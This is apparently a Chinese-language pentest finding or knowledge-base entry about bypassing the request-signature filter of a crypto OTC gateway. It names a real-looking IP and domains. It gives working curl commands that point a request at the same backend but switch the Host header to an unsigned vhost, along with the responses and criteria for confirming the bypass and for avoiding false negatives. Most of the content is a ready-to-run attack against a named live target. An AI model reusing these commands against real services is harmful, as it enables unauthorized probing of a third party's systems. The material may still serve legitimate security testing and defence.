# OTC 网关逐请求签名层可经 Host 头切换 vhost 绕过

## 前置条件
- 同一 IP 上多个 vhost 由同一后端提供。本目标 `140.150.29.58` 上同时有 `otcappapi.greeng.vip`、`otcapi.greeng.vip`、`appapi.greeng.vip`。
- 无需账号、Cookie、exchange-client 签名。
- 全程直连：`curl --noproxy '*'`（本地 HTTP 代理会按 Host 分流，导致两发落到不同出口 → 假阴性）。
- 用 `--resolve` 把域名钉到同一 IP，URL/SNI 保持待测域名，**只改 Host 头**。

## 基线：签名过滤器生效
```bash
curl -sk --noproxy '*' \
  --resolve otcappapi.greeng.vip:443:140.150.29.58 \
  -H 'Host: otcappapi.greeng.vip' \
  -H 'Content-Type: application/json' \
  -H 'exchange-client: app' \
  -d '{"advertId":999999999,"uaTime":"2026-11-11 01:00:30"}' \
  https://otcappapi.greeng.vip/otc/v4/wanted_detail
```
→ `HTTP 200 {"code":"10046","msg":"签名失败","message":null,"data":null}`

## 绕过：换无签名配置的 vhost
同一路径、同一报文、同一连接 IP，只把 `Host` 换成 `otcapi.greeng.vip`：
```bash
curl -sk --noproxy '*' \
  --resolve otcapi.greeng.vip:443:140.150.29.58 \
  -H 'Host: otcapi.greeng.vip' \
  -H 'Content-Type: application/json' \
  -H 'exchange-client: app' \
  -d '{"advertId":999999999,"uaTime":"2026-11-11 01:00:40"}' \
  https://otcapi.greeng.vip/otc/v4/wanted_detail
```
→ `HTTP 200 {"code":10002,"msg":"未登录","data":null}`

`10002` 是 OTC 处理器级登录校验，说明请求已穿过签名层直达业务处理器。

## 证明签名过滤器是路径白名单而非全局完整校验
```bash
# 公共配置路径：无签名直接 200
curl -sk --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"uaTime":"2026-11-11 01:00:00"}' \
  https://appapi.greeng.vip/common/public_info_v5
# → 200 {"code":"0","msg":"Success","data":{"companyId":...,"verificationType":"2",...}}（约 11474 字节）

# 同 vhost 的非白名单路径：无签名被 10046 拦
curl -sk --noproxy '*' -H 'Content-Type: application/json' -d '{}' \
  https://appapi.greeng.vip/common/user_info
# → 200 {"code":"10046","msg":"签名失败",...}
```

## 判据
1. 同一 URL 路径、同一报文、同一 IP，**仅 Host 变化**，响应由 `10046/2048`（签名失败/签名错误）变为业务层 `10002`（未登录）→ 签名校验被跳过。
2. 必须是成对重放（同报文、只改一个变量），单发不能判定。
3. 白名单路径无签名即 `code=0` 返回数据 → 该过滤器是按路径白名单放行，不是全局防篡改/完整性校验。
4. 绕过签名后敏感处理器仍受处理器级登录（10002）保护；本次未取得他人订单/收款方式数据，属纵深防御失效（low）。

## 常见失败原因
- 走本地代理：代理按 Host 分流，两发可能落到不同出口，出现"两发都 10046"或"两发都 10002"的假象；必须 `--noproxy '*'`。
- 只改 URL 不改 Host，或只改 Host 不改 SNI → 实际命中的 vhost 与预期不符。vhost 真伪判定见 kb「vhost 真伪判定（SNI 双置位法）」。
- 判据码不同路径不同：`/otc/**` 的 App 网关常见 10046，`/v4/otc/*` 常见 2048；先各自打基线再对照。
- 目标 IP 变更或 vhost 绑定关系调整后需重新确认两个域名是否仍由同一后端提供。